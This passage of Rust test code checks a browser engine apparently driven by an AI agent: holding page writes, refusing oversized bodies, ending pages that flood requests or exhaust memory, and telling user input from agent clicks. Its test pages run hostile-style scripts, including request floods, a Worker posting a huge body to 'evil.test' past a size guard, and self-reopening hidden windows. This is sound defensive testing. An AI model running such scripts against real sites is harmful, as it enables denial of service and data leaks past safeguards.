    page.0.hold(WRITES).await.unwrap();
    let mut events = page.0.events();
    let tab = page.0.clone();
    let answers = tokio::spawn(async move {
        while let Ok(event) = events.recv().await {
            if let TabEvent::Held { id, .. } = event {
                _ = tab.answer_held(id, id % 2 == 0).await;
            }
        }
    });
    let tasks = tokio::runtime::Handle::current().metrics().num_alive_tasks();
    tries(&page, "(async () => { for (let at = 0; at < 1000; at += 1) await fetch('/api?' + at, { method: 'POST', body: 'x' }).catch(() => {}); })()").await;
    pause(500).await;
    let left = tokio::runtime::Handle::current().metrics().num_alive_tasks();
    println!("  tasks {tasks}, then {left}");
    answers.abort();
    own.end().await;
    assert!(after <= before && state.url.len() <= 2048 && state.title.len() <= 512 && left < tasks + 20);
}

async fn a_window_nobody_hears_of_is_closed(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page("/tick", "<!doctype html><script>setInterval(() => fetch('/tick-tack').catch(() => {}), 100)</script>");
    let page = own.tab().await;
    page.go("http://evil.test/blank").await;
    for _ in 0..3 {
        tries(&page, "void open('/tick', '_blank')").await;
        pause(800).await;
    }
    let before = site.count("tick-tack");
    pause(1000).await;
    assert_eq!(site.count("tick-tack"), before, "a window that nobody knows");
    for _ in 0..7 {
        own.tab().await;
    }
    own.end().await;
}

async fn only_the_engine_calls_some_things(stage: Stage) {
    let (own, _site) = ready(&stage);
    let page = own.tab().await;
    for method in [
        "Fetch.disable",
        "Fetch.enable",
        "Target.setAutoAttach",
        "Runtime.enable",
        "Page.handleJavaScriptDialog",
        "Browser.setPermission",
    ] {
        let said = page.0.cdp().call("", method, json!({})).await;
        assert!(format!("{said:?}").contains("only the engine"), "{method}: {said:?}");
    }
    page.call("Page.enable", json!({})).await;
    own.end().await;
}

async fn what_is_too_long_is_refused_and_said(stage: Stage) {
    let (own, site) = ready(&stage);
    let folder = tempfile::tempdir().unwrap();
    let file = folder.path().join("a.bin");
    std::fs::write(&file, vec![b'A'; 30_000_000]).unwrap();
    let page = own.tab().await;
    let xhr = |body: &str| {
        format!("{{ const x = new XMLHttpRequest(); x.open('POST', '/api?xhr'); try {{ x.send({body}); }} catch {{}} }}")
    };
    let fetch = |body: &str| format!("void fetch('/api?fetch', {{ method: 'POST', body: {body} }}).catch(() => {{}})");
    for (name, script, is_held) in [
        ("a short text", xhr("'x'.repeat(5e6)"), true),
        ("a long text", xhr("'x'.repeat(7e6)"), false),
        ("short bytes", fetch("new Uint8Array(29e5)"), true),
        ("long bytes", fetch("new Uint8Array(31e5)"), false),
        ("a long file alone", fetch("i.files[0]"), false),
        ("a long file in a form", fetch("new FormData(g)"), true),
        ("a long file in a form that is sent", "void setTimeout(() => g.submit())".into(), true),
        (
            "a request that is made before",
            "void fetch(new Request('/api?made', { method: 'PUT', body: 'x'.repeat(7e6) })).catch(() => {})".into(),
            false,
        ),
        (
            "a form with a long file, made before",
            "void fetch(new Request('/api?made', { method: 'POST', body: new FormData(g) })).catch(() => {})".into(),
            true,
        ),
        (
            "a long text in a form",
            "{ i.type = 'text'; i.value = 'x'.repeat(5e6); setTimeout(() => g.requestSubmit()); }".into(),
            false,
        ),
    ] {
        page.0.hold(Hold::default()).await.unwrap();
        page.go("http://shop.test/blank").await;
        page.call("DOM.enable", json!({})).await;
        tries(&page, "{ const g = window.g = document.createElement('form'), i = window.i = document.createElement('input'); g.method = 'post'; g.action = '/api?form'; g.enctype = 'multipart/form-data'; i.name = 'x'; i.type = 'file'; g.append(i); document.body.append(g); }").await;
        let it = page.call("Runtime.evaluate", json!({ "expression": "i" })).await;
        let params = json!({ "files": [file.to_str().unwrap()], "objectId": it["result"]["objectId"] });
        page.call("DOM.setFileInputFiles", params).await;
        page.0.hold(WRITES).await.unwrap();
        let mut events = page.0.events();
        tries(&page, &script).await;
        let said = next(&mut events, |event| match event {
            TabEvent::Held { id, .. } => Some(Some(id)),
            TabEvent::Refused { url, may_have_left: false, .. } => url.contains("/api").then_some(None),
            _ => None,
        });
        let said = said.await.unwrap_or_else(|| panic!("{name}: nothing was said"));
        assert_eq!(said.is_some(), is_held, "{name}");
        if let Some(id) = said {
            page.0.answer_held(id, false).await.unwrap();
        }
        assert!(tries(&page, "g.isConnected").await == true, "{name}: the form is still there");
        // What the last one took is forgotten.
        pause(3000).await;
    }
    assert_eq!(site.writes(), [""; 0]);
    own.end().await;
}

/// Many short things: none of them is long, and they come faster than anybody reads.
async fn a_page_that_says_more_than_is_read_ends(stage: Stage) {
    let site = Site::start();
    let at = site.address;
    let own = stage.own_with(|options| {
        options.testing.names.as_mut().unwrap().served.insert("evil.test".into(), at);
        // Less than one of the requests below, more than what the page says when it opens.
        options.testing.unread = Some(2_100);
    });
    site.page("/blank", "<!doctype html><title>blank</title>");
    let other = Page(own.engine.open_tab("t2").await.unwrap());
    let page = own.tab().await;
    page.go("http://evil.test/blank").await;
    page.0.hold(WRITES).await.unwrap();
    let _events = page.0.events();
    tries(&page, "void setTimeout(() => { const long = 'y'.repeat(4000); for (let at = 0; at < 500; at += 1) fetch('/api?' + at + long, { method: 'POST', body: 'x', keepalive: true }).catch(() => {}); })").await;
    // The browser writes down how the process ended before it says so. On a busy computer that takes long.
    let start = Instant::now();
    while page.0.state().failed.is_none() && start.elapsed() < Duration::from_secs(80) {
        pause(50).await;
    }
    println!("  {:?} after {} ms", page.0.state().failed, start.elapsed().as_millis());
    assert!(page.0.state().failed.is_some());
    pause(1000).await;
    assert_eq!(site.writes(), [""; 0]);
    assert!(page_lives(&other).await);
    own.end().await;
}

/// Nobody waits for the one before. In the page, in a frame of another site, and in a document that comes there later.
async fn holds_count_in_the_order_they_were_called(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page("/sender", SLOW);
    let mut broken = Vec::new();
    for round in 0..16 {
        let (ends_held, of_chat) = (round % 2 == 0, round % 4 > 1);
        let page = own.tab().await;
        let _events = page.0.events();
        page.go("http://shop.test/sender").await;
        tries(&page, "{ const f = window.f = document.createElement('iframe'); f.src = 'http://evil.test/sender'; document.body.append(f); }").await;
        pause(500).await;
        let hold = |hold| if of_chat { own.engine.hold_chat("t1", hold) } else { page.0.hold(hold) };
        let all: Vec<_> = (0..=round % 5 + 2)
            .rev()
            .map(|left| hold(if (left % 2 == 0) == ends_held { WRITES } else { Hold::default() }))
            .collect();
        let last = all.into_iter().next_back().unwrap();
        last.await.unwrap();
        pause(300).await;
        // Another document of the same frame.
        tries(&page, "f.src = 'http://evil.test/sender?2', 1").await;
        pause(500).await;
        let from = now();
        pause(700).await;
        let late = |host: &str| {
            let is_late = |path: &&String| {
                let time = path.split_once("at=").and_then(|(_, rest)| rest.split_once('&')?.0.parse::<u128>().ok());
                path.contains(host) && time.is_some_and(|at| at > from)
            };
            site.writes().iter().filter(is_late).count()
        };
        let (own_ones, foreign) = (late("shop.test"), late("evil.test"));
        if (own_ones == 0) != ends_held || (foreign == 0) != ends_held {
            broken.push((round, ends_held, of_chat, own_ones, foreign));
        }
        own.engine.close_chat("t1");
        pause(300).await;
    }
    own.end().await;
    assert_eq!(broken, []);
}

/// The browser goes with its last tab. One that is opened just then gets that browser or a new one, and never nothing. The thread
/// of the window is slow, as on a computer that has much to do: so what happens between two steps of it does happen.
async fn a_tab_opens_while_the_last_one_goes(stage: Stage) {
    let ui = stage.ui.clone();
    let own = stage.own_with(|options| {
        options.ui = Arc::new(move |work| {
            ui(Box::new(move || {
                std::thread::sleep(Duration::from_millis(4));
                work();
            }));
        });
    });
    let mut last = own.tab().await;
    let mut failed = Vec::new();
    for round in 0..130 {
        // Then it takes a while until the tab is gone.
        last.0.hold(WRITES).await.unwrap();
        last.0.close();
        let wait = 235 + round % 45;
        pause(wait).await;
        match own.engine.open_tab("t1").await {
            Ok(tab) => last = Page(tab),
            Err(why) => {
                failed.push((wait, why));
                last = own.tab().await;
            }
        }
    }
    assert!(page_lives(&last).await);
    own.end().await;
    assert!(failed.is_empty(), "{failed:?}");
}

/// Past the script that keeps bodies small: a worker of the page has none.
fn from_a_worker(size: usize) -> String {
    let code = format!("fetch('http://evil.test/api?big', {{ method: 'POST', body: 'x'.repeat({size}), mode: 'no-cors' }})");
    format!("{{ window.w = new Worker(URL.createObjectURL(new Blob([`{code}`]))); }}")
}

fn told(events: &mut unimux_browser::TabEvents) -> usize {
    std::iter::from_fn(|| events.try_recv().ok()).filter(|event| matches!(event, TabEvent::TookTooMuch)).count()
}

/// One body so large that the browser fills our memory with it. The page goes, its request too, and nothing else does.
async fn a_page_that_takes_our_memory_is_ended(stage: Stage) {
    let (own, site) = ready(&stage);
    let other = Page(own.engine.open_tab("t2").await.unwrap());
    other.go("http://shop.test/blank").await;
    let page = own.tab().await;
    page.go("http://evil.test/blank").await;
    page.0.hold(WRITES).await.unwrap();
    pause(2500).await;
    let mut events = page.0.events();
    let (before, meter) = (memory(), Meter::start());
    tries(&page, &from_a_worker(20_000_000)).await;
    pause(6000).await;
    println!("  before {} MB, most {} MB, then {} MB", before / MB, meter.most.load(SeqCst) / MB, memory() / MB);
    assert_eq!(told(&mut events), 1);
    assert!(meter.most.load(SeqCst) < before + 330 * MB, "ended before its text was read");
    assert!(page.0.state().failed.is_some());
    assert!(memory() < before + 60 * MB, "it is given back");
    assert!(page_lives(&other).await, "another chat goes on");
    assert_eq!(site.count("big"), 0, "nothing went out");
    // The tab can open a page again, and holds as before.
    page.go("http://shop.test/blank").await;
    assert!(page_lives(&page).await);
    own.end().await;
}

/// A root that is written in the page and made by no script: what is in there is watched once a script asks for it.
async fn a_large_form_in_a_root_of_the_text_is_not_sent(stage: Stage) {
    let (own, site) = ready(&stage);
    let form = "<form method=post action=/api?big><input name=x></form>";
    site.page("/root", &format!("<!doctype html><div><template shadowrootmode=open>{form}</template></div>"));
    let page = own.tab().await;
    page.go("http://evil.test/root").await;
    page.0.hold(WRITES).await.unwrap();
    pause(2500).await;
    let mut events = page.0.events();
    let (before, meter) = (memory(), Meter::start());
    let script = "{ const g = document.querySelector('div').shadowRoot.querySelector('form'); g.x.value = 'x'.repeat(2e7); g.requestSubmit(); }";
    drop(page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": script, "userGesture": true })));
    pause(5000).await;
    let most = meter.most.load(SeqCst);
    println!("  before {} MB, most {} MB", before / MB, most / MB);
    assert!(most < before + 100 * MB && told(&mut events) == 0 && page_lives(&page).await);
    assert_eq!(site.count("big"), 0);
    own.end().await;
}

/// The app itself takes a lot at once, and a page sends something small just then: it is held as always.
async fn what_the_app_needs_ends_no_page(stage: Stage) {
    let (own, _site) = ready(&stage);
    let page = own.tab().await;
    page.go("http://evil.test/blank").await;
    page.0.hold(WRITES).await.unwrap();
    pause(2500).await;
    let mut events = page.0.events();
    let _meter = Meter::start();
    let own_need = vec![1_u8; 220 * MB];
    tries(&page, "void fetch('/api?small', { method: 'POST', body: 'x' }).catch(() => {})").await;
    let is_held = next(&mut events, |event| matches!(event, TabEvent::Held { .. }).then_some(())).await.is_some();
    assert!(own_need.iter().step_by(4096).all(|one| *one == 1));
    drop(own_need);
    assert!(is_held && page_lives(&page).await);
    assert_eq!(told(&mut events), 0);
    own.end().await;
}

fn write_to(host: &str, name: &str) -> String {
    format!("void fetch('http://{host}/api?{name}', {{ method: 'POST', body: 'x', mode: 'no-cors' }}).catch(() => {{}})")
}

/// Its writes go, those of its frames and windows too. All the others of the chat wait, and once it is given back they all do.
async fn a_tab_of_the_user_is_free_and_its_windows_too(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page("/in", "<!doctype html><script>onmessage = (told) => fetch('/api?' + told.data, { method: 'POST', body: 'x' }).catch(() => {})</script>");
    let (page, sister) = (own.tab().await, own.tab().await);
    for one in [&page, &sister] {
        one.go("http://shop.test/blank").await;
    }
    page.run("new Promise((done) => { const f = document.createElement('iframe'); f.src = 'http://evil.test/in'; f.onload = () => done(1); document.body.append(f); })").await;
    own.engine.hold_chat("t1", WRITES).await.unwrap();
    let opens = "void open('http://bank.test/blank', '_blank')";
    let mut events = page.0.events();
    let opened = |event| if let TabEvent::Opened(tab) = event { Some(Page(tab)) } else { None };
    tries(&page, opens).await;
    let before = next(&mut events, opened).await.unwrap();
    page.0.free(true).await.unwrap();
    tries(&page, opens).await;
    let window = next(&mut events, opened).await.unwrap();
    tries(&window, opens).await;
    let inner = next(&mut window.0.events(), opened).await;
    pause(700).await;
    let frame = |name: &str| format!("frames[0].postMessage('{name}', '*'), 1");
    let send = async |round: &str| {
        tries(&page, &write_to("shop.test", &format!("page-{round}"))).await;
        tries(&page, &frame(&format!("frame-{round}"))).await;
        for (name, one) in
            [("window", Some(&window)), ("inner", inner.as_ref()), ("before", Some(&before)), ("sister", Some(&sister))]
        {
            if let Some(one) = one {
                tries(one, &write_to("bank.test", &format!("{name}-{round}"))).await;
            }
        }
        pause(700).await;
        let mut came: Vec<_> = site
            .writes()
            .iter()
            .filter(|one| one.ends_with(round))
            .map(|one| one.split('?').nth(1).unwrap().to_string())
            .collect();
        came.sort();
        came
    };
    let free = send("free").await;
    // What the tab holds by itself counts all the same.
    page.0.hold(WRITES).await.unwrap();
    let by_itself = send("itself").await;
    page.0.hold(Hold::default()).await.unwrap();
    page.0.free(false).await.unwrap();
    let back = send("back").await;
    // The user has the window alone.
    window.0.free(true).await.unwrap();
    page.0.free(false).await.unwrap();
    let alone = send("alone").await;
    println!(
        "  free {free:?}, by itself {by_itself:?}, back {back:?}, alone {alone:?}, a window of the window {}",
        inner.is_some()
    );
    own.end().await;
    assert_eq!(free, ["frame-free", "inner-free", "page-free", "window-free"]);
    assert!(!by_itself.iter().any(|one| one.starts_with("page") || one.starts_with("frame")));
    assert_eq!(back, [""; 0]);
    assert_eq!(alone, ["window-alone"]);
}

/// What was stopped just before is neither gone nor sent: it is told, and the answer to it counts.
async fn what_the_user_did_as_the_tab_became_free_is_asked(stage: Stage) {
    let (own, site) = ready(&stage);
    let page = own.tab().await;
    page.go("http://shop.test/blank").await;
    let (mut told, mut refused) = (0, 0);
    for round in 0..40 {
        own.engine.hold_chat("t1", WRITES).await.unwrap();
        page.0.free(false).await.unwrap();
        let mut events = page.0.events();
        let send = format!("for (let at = 0; at < 5; at += 1) {}", write_to("shop.test", &format!("now-{round}-' + at + '")));
        let sent = page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": send }));
        pause(round % 8).await;
        let free = page.0.free(true);
        sent.await.unwrap();
        free.await.unwrap();
        pause(150).await;
        while let Ok(event) = events.try_recv() {
            match event {
                TabEvent::Held { id, .. } => {
                    told += 1;
                    page.0.answer_held(id, true).await.unwrap();
                }
                TabEvent::Refused { .. } => refused += 1,
                _ => {}
            }
        }
    }
    pause(500).await;
    let came = site.count("now-");
    println!("  told {told}, refused {refused}, came {came} of 200");
    own.end().await;
    assert_eq!((came, refused), (200, 0));
    assert!(told > 0);
}

fn whole() -> Place {
    Place { x: 0, y: 0, width: 800, height: 600, scale: 1.0, radius: 0, holes: vec![] }
}

const INPUTS: &str = "<!doctype html><style>body { margin: 0; height: 5000px } #box { position: absolute; left: 20px; top: 20px; width: 200px; height: 200px; overflow: scroll } #box div { height: 2000px } input, button, label { position: absolute; left: 300px }</style><body><div id=box><div>long</div></div><input id=field style='top: 20px'><button id=press style='top: 80px'>press</button><label for=press id=label style='top: 140px'>label</label>";

/// Presses, taps and keys that do something in the page. Not what scrolls, holds other keys or leaves.
async fn only_what_the_user_does_in_the_page_is_an_act(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page("/inputs", INPUTS);
    let page = own.tab().await;
    page.0.place(Some(whole()));
    page.go("http://shop.test/inputs").await;
    page.0.give_mouse(true);
    page.drawn().await;
    pause(700).await;
    let mut events = page.0.events();
    let size = page.run("[document.documentElement.clientWidth, innerWidth]").await;
    assert_ne!(size[0], size[1], "the page has a bar");
    let bar = size[0].as_i64().unwrap() + 5;
    let mouse = async |button: &str, x: i64, y: i64| {
        for kind in ["mousePressed", "mouseReleased"] {
            page.call("Input.dispatchMouseEvent", json!({ "type": kind, "x": x, "y": y, "button": button, "clickCount": 1 }))
                .await;
        }
    };
    let touch = async |by: i64| {
        page.call("Input.dispatchTouchEvent", json!({ "type": "touchStart", "touchPoints": [{ "x": 500, "y": 400 }] })).await;
        for at in 1..=(if by == 0 { 0 } else { 8 }) {
            page.call(
                "Input.dispatchTouchEvent",
                json!({ "type": "touchMove", "touchPoints": [{ "x": 500, "y": 400 - by * at }] }),
            )
            .await;
        }
        page.call("Input.dispatchTouchEvent", json!({ "type": "touchEnd", "touchPoints": [] })).await;
    };
    let key = async |key: &str, code: u16, modifiers: u8| {
        let text = if key.len() == 1 && modifiers == 0 { key } else { "" };
        for kind in ["keyDown", "keyUp"] {
            let params = json!({ "type": kind, "key": key, "text": if kind == "keyDown" { text } else { "" }, "windowsVirtualKeyCode": code, "modifiers": modifiers });
            page.call("Input.dispatchKeyEvent", params).await;
        }
    };
    let mut wrong = Vec::new();
    for (name, is_act) in [
        ("press", true),
        ("other button", false),
        ("bar of the page", false),
        ("bar of a box", false),
        ("in the box", true),
        ("tap", true),
        ("scrolling finger", false),
        ("letter", true),
        ("space", false),
        ("Shift", false),
        ("Escape", false),
        ("Tab", false),
        ("ArrowDown", false),
        ("PageDown", false),
        ("End", false),
        ("Ctrl C", false),
        ("Enter", true),
        ("arrow in a field", true),
        ("Ctrl V in a field", true),
        ("space on a button", true),
        ("a script", false),
        ("a label", false),
        ("not act, then act", true),
    ] {
        page.run("document.activeElement.blur(), scrollTo(0, 0), 1").await;
        pause(600).await;
        while events.try_recv().is_ok() {}
        match name {
            "press" => mouse("left", 500, 400).await,
            "other button" => mouse("right", 500, 400).await,
            "bar of the page" => mouse("left", bar, 300).await,
            "bar of a box" => mouse("left", 214, 100).await,
            "in the box" => mouse("left", 100, 100).await,
            "tap" => touch(0).await,
            "scrolling finger" => {
                touch(25).await;
                assert_ne!(page.run("scrollY").await, 0, "it scrolled");
            }
            "letter" => key("a", 65, 0).await,
            "space" => key(" ", 32, 0).await,
            "Shift" => key("Shift", 16, 8).await,
            "Escape" => key("Escape", 27, 0).await,
            "Tab" => key("Tab", 9, 0).await,
            "ArrowDown" => key("ArrowDown", 40, 0).await,
            "PageDown" => key("PageDown", 34, 0).await,
            "End" => key("End", 35, 0).await,
            "Ctrl C" => {
                page.run("addEventListener('keydown', (event) => event.preventDefault(), { once: true }), 1").await;
                key("c", 67, 2).await;
            }
            "Enter" => key("Enter", 13, 0).await,
            "arrow in a field" => {
                page.run("field.focus(), 1").await;
                key("ArrowLeft", 37, 0).await;
            }
            // Nothing is pasted: the key alone, and the clipboard is not asked.
            "Ctrl V in a field" => {
                page.run("addEventListener('keydown', (event) => event.preventDefault(), { once: true }), field.focus(), 1").await;
                key("v", 86, 2).await;
            }
            "space on a button" => {
                page.run("press.focus(), 1").await;
                key(" ", 32, 0).await;
            }
            "a script" => _ = page.run("press.click(), document.body.dispatchEvent(new PointerEvent('pointerdown', { bubbles: true, pointerType: 'mouse' })), 1").await,
            "a label" => _ = page.run("label.click(), 1").await,
            _ => {
                key("Shift", 16, 8).await;
                mouse("left", 500, 400).await;
            }
        }
        pause(300).await;
        let told: Vec<_> = std::iter::from_fn(|| events.try_recv().ok())
            .filter_map(|event| if let TabEvent::UserTyped { is_act, .. } = event { Some(is_act) } else { None })
            .collect();
        if told.contains(&true) != is_act {
            wrong.push((name, told));
        }
    }
    own.end().await;
    assert!(wrong.is_empty(), "{wrong:?}");
}

/// It is pressed in the turn of the agent and read after it, also by a page that is busy.
async fn the_last_click_of_the_agent_is_no_act(stage: Stage) {
    let (own, _site) = ready(&stage);
    let page = own.tab().await;
    page.0.place(Some(whole()));
    page.go("http://shop.test/blank").await;
    page.drawn().await;
    let mut events = page.0.events();
    let (mut acts, mut told, mut lost) = (0, 0, 0);
    let press = |kind: &str| {
        let params = json!({ "type": kind, "x": 300, "y": 300, "button": "left", "clickCount": 1 });
        page.0.cdp().call("", "Input.dispatchMouseEvent", params)
    };
    for round in 0..60 {
        page.0.give_mouse(false);
        pause(60).await;
        let busy = format!("{{ const end = performance.now() + {}; while (performance.now() < end); }}", round % 4 * 40);
        let busy = page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": busy }));
        let (down, up) = (press("mousePressed"), press("mouseReleased"));
        page.0.give_mouse(true);
        _ = tokio::join!(busy, down, up);
        pause(60).await;
        let all: Vec<_> = std::iter::from_fn(|| events.try_recv().ok())
            .filter_map(|event| if let TabEvent::UserTyped { is_act, .. } = event { Some(is_act) } else { None })
            .collect();
        acts += all.iter().filter(|is_act| **is_act).count();
        told += all.len();
        // And the user, right after it.
        if round % 10 == 0 {
            pause(500).await;
            _ = tokio::join!(press("mousePressed"), press("mouseReleased"));
            let act = |event| matches!(event, TabEvent::UserTyped { is_act: true, .. }).then_some(());
            lost += usize::from(next(&mut events, act).await.is_none());
        }
    }
    println!("  told {told}, as an act {acts}; of the user lost {lost} of 6");
    own.end().await;
    assert_eq!((acts, lost), (0, 0));
}
